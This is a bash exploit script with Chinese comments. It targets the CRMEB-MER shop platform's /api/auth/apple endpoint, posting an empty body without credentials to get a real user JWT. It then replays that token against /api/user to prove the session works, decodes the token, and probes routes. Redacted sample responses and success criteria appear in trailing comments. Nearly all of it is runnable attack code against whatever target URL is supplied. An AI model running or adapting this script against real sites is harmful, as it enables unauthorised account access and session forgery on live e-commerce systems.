#!/usr/bin/env bash
# CRMEB-MER /api/auth/apple 空 body 免凭据签发真实用户 JWT
# 用法：bash crmeb_apple_unauth_jwt.sh https://<target>
# 注意：必须 --noproxy '*'（本机/平台代理会污染回包，造成假阴性）
set -u
T="${1:-https://TARGET}"
NOPROXY=(--noproxy '*' -sS -k)

echo "== [0] 先确认接口来自前端（可选，别靠猜） =="
# H5 主包会引用 auth/apple；命中即说明该路由真实存在于 appApi
# curl "${NOPROXY[@]}" "$T/" | grep -oE '/static/js/index\.[a-z0-9]+\.js'

echo
echo "== [1] 空 body 打 Apple 登录（无 openId / 无 phone / 无 Cookie / 无 Token） =="
RESP="$(curl "${NOPROXY[@]}" -i -X POST "$T/api/auth/apple" \
  -H 'Content-Type: application/json' --data '{}')"
echo "$RESP"

TOKEN="$(printf '%s' "$RESP" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')"
if [ -z "$TOKEN" ]; then
  echo "[-] 没拿到 token：检查 (a) 是否 --noproxy '*' 直连 (b) body 是否严格为 {} 且带 Content-Type (c) 该站点是否真的有 auth/apple 路由"
  exit 1
fi
echo
echo "[+] token 已获取（入库脱敏，实际复现时会拿到真实值）"

echo
echo "== [2] 用该 token 回读登录态接口，证明是真实可用会话 =="
curl "${NOPROXY[@]}" "$T/api/user" -H "X-Token: Bearer $TOKEN"
echo

echo
echo "== [3] 解码 JWT payload（应看到 jti:[<uid>,\"user\"]） =="
printf '%s' "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo

echo
echo "== [4] 路由存在性对照（区分真接口 vs SPA 兜底 HTML） =="
echo "--- /api/auth/login（应为 JSON 400 请输入账号）"
curl "${NOPROXY[@]}" -X POST "$T/api/auth/login" -H 'Content-Type: application/json' --data '{}' | head -c 200; echo
echo "--- /api/apple_login（SPA 兜底 HTML）"
curl "${NOPROXY[@]}" -X POST "$T/api/apple_login" -H 'Content-Type: application/json' --data '{}' | head -c 120; echo

# ---- 实测原始回显样式（脱敏） ----
# POST /api/auth/apple  {}  ->
# HTTP/2 200
# {"status":200,"message":"success","data":{
#   "token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.<REDACTED>.…",
#   "exp":31536000,"expires_time":<ts>,
#   "user":{"uid":<uid>,"wechat_user_id":<n>,"account":"<REDACTED_ACCOUNT>","sex":0,
#           "nickname":"用户****","phone":null,"now_money":"0.00",
#           "user_type":"app","isNew":true}}}
# GET /api/user  X-Token: Bearer <token> ->
# {"status":200,"message":"success","data":{"uid":<uid>,"account":"<REDACTED_ACCOUNT>","now_money":"0.00",...}}
# JWT payload: {"iss":"<host>","aud":"<host>","iat":<ts>,"nbf":<ts>,"exp":<ts+31536000>,"jti":[<uid>,"user"]}
#
# 判据：空 body 得到 200 + token + user 对象；token 能读 /api/user；jti 内的 uid 与 user.uid 一致。
